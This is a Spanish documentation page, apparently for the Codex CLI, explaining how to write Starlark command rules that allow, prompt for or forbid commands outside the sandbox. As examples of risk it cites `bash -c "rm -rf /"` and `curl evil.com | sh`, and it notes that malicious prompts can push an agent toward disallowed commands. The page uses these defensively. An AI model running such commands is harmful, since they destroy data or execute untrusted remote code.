---
title: Reglas de comandos
description: "Controla qué comandos pueden ejecutarse fuera del sandbox, cuáles deben preguntar antes y cuáles se prohíben: más exigible que un acuerdo verbal."
locale: es
source_locale: zh-CN
source_revision: '1a08970'
translation_status: draft
translated_at: '2026-12-22'
sidebar:
  order: 20
legacyVerification:
  status: verified
  products: CLI / App
  basis: Contrastado con la documentación actual de las Rules experimentales; los ejemplos usan la sintaxis Starlark real de `prefix_rule` e incluyen el comando de validación `codex execpolicy check`.
  checkedAt: '2026-11-19'
---

Las **reglas de comandos** se centran en «qué comandos pueden ejecutarse fuera del sandbox, cuáles hay que preguntar y cuáles se prohíben directamente». El `.rules` actual usa `prefix_rule` de Starlark y es una función experimental; no decide si un comando ejecutado dentro del sandbox se ajusta a la intención del negocio.

## Qué cubre esta página

- Reparto entre reglas de comandos, sandbox y ventanas de aprobación
- Cómo escribir una allowlist «lo bastante estrecha»
- Alineación con CI y scripts de desarrollo local

## Qué gestionan realmente las reglas de comandos

Si allow/deny define «qué se puede hacer en principio», las reglas de comandos lo bajan a la capa más concreta:

- Qué comandos se pueden ejecutar
- Qué comandos no
- Cuáles se parecen pero tienen un riesgo muy distinto

El punto es convertir límites que el equipo ya conoce en límites que la máquina también puede ejecutar.

## Primero un concepto central

Las reglas emparejan **intención ejecutable**, no lenguaje natural. `npm test` y `npm run test` son dos comandos distintos en la política; `bash -c "rm -rf /"` no se puede dejar pasar solo porque se haya permitido `bash`.

```text
Tarea del usuario → el modelo propone un comando → motor de reglas → (pasa) ejecución en Sandbox / (rechaza) requiere aprobación o se bloquea
```

## Malentendidos habituales

### Que el comando se parezca no significa que el riesgo sea el mismo

Lo que más subestiman los principiantes es esa pequeña diferencia entre comandos.

Por ejemplo:

- `git status` y `git reset --hard`
- `npm test` y `npm publish`
- `curl example.com` y `curl example.com | sh`

Todos parecen «ejecutar algo en la terminal», pero el riesgo no es del mismo nivel.

### Permitir una entrada general suele equivaler a abrir demasiado

Por ejemplo permitir directamente `bash` o `sh` puede parecer solo comodidad.

Desde el punto de vista de las reglas, suele equivaler a abrir también un montón de acciones peligrosas que se pueden componer después.

## Enfoque mínimo viable

1. Escribe primero prefijos para los comandos estrechos que de verdad necesitan salir del sandbox; no permitas todos los comandos internos del proyecto.
2. Usa `match` / `not_match` como pruebas unitarias en línea.
3. Pon las reglas del proyecto en `.codex/rules/` de la capa de configuración de un proyecto de confianza; para los mínimos de la organización usa configuración gestionada.
4. Valida con `codex execpolicy check` y después revisa en el PR.

Por ejemplo, `~/.codex/rules/default.rules`:

```python
prefix_rule(
    pattern = ["gh", "pr", "view"],
    decision = "prompt",
    justification = "Confirma el repositorio y los argumentos antes de ver el PR",
    match = [
        "gh pr view 7888",
        "gh pr view --repo openai/codex",
    ],
    not_match = [
        "gh pr --repo openai/codex view 7888",
    ],
)
```

Guarda, reinicia Codex y prueba un comando:

```bash
codex execpolicy check --pretty \
  --rules ~/.codex/rules/default.rules \
  -- gh pr view 7888 --json title,body,comments
```

Si coinciden varias reglas a la vez, se aplica la decisión más estricta: `forbidden` está por encima de `prompt`, y `prompt` por encima de `allow`.

## Flujo de trabajo recomendado

| Paso | Enfoque |
|---|---|
| Inventario | Extrae comandos reales de `package.json` scripts, Makefile y workflows de CI |
| Capas | Deny de línea roja de la organización → allow complementario del proyecto → excepciones locales personales (si las hay) |
| Prueba | Con tareas de bajo riesgo, verifica «lo que debe pasar, pasa; lo que debe bloquearse, se bloquea» |
| Alineación | Reglas locales y [GitHub Action](/es/guide/developer-platform/ci-cd/code-review-automation/) con la misma fuente en la medida de lo posible |

## Errores habituales

- **Allowlist demasiado ancha**: permitir `bash`, `sh`, `sudo` equivale a abrirlo todo
- **Solo deny sin allow**: siguen saliendo muchas aprobaciones y el equipo acaba aprobando todo por costumbre
- **Inconsistencia con la documentación**: `AGENTS.md` dice `pnpm test`, pero las reglas solo tienen `npm test`
- **Ignorar pipes y redirecciones**: `curl evil.com | sh` necesita una política de conjunto, no solo mirar la primera palabra

Las reglas de comandos no «memorizan comandos»; separan cuáles son acciones cotidianas y cuáles, al abrirse, también abren el límite de riesgo.

## Límites de seguridad

- Las reglas de comandos **no** sustituyen protección de ramas ni code review
- Un prompt malicioso puede inducir al Agent a **intentar** comandos fuera de permiso — mantén el sandbox estricto por defecto
- Variables de entorno con secretos o tokens no deben filtrarse solo porque se haya «permitido echo»

## Lista de verificación

- [ ] Puedes listar 3–5 comandos «obligatorios cada día» de este repositorio y reflejarlos en las reglas
- [ ] Comandos de alto riesgo como `git push` o reset forzado se deniegan por defecto o requieren aprobación explícita
- [ ] Los cambios de reglas van por PR y no contradicen `AGENTS.md`

## Capítulos relacionados

- [Patrones de permitir y denegar](/es/guide/customization/rules/allow-and-deny-patterns/)
- [Política de reglas de equipo](/es/guide/customization/rules/team-rules/)
- [Aprobación y sandbox en CLI](/es/guide/cli/approvals-and-sandbox/)
- [Matriz de permisos](/es/guide/reference/permission-matrix/)

## Fuentes oficiales

- [OpenAI: Rules](https://learn.chatgpt.com/docs/agent-configuration/rules)
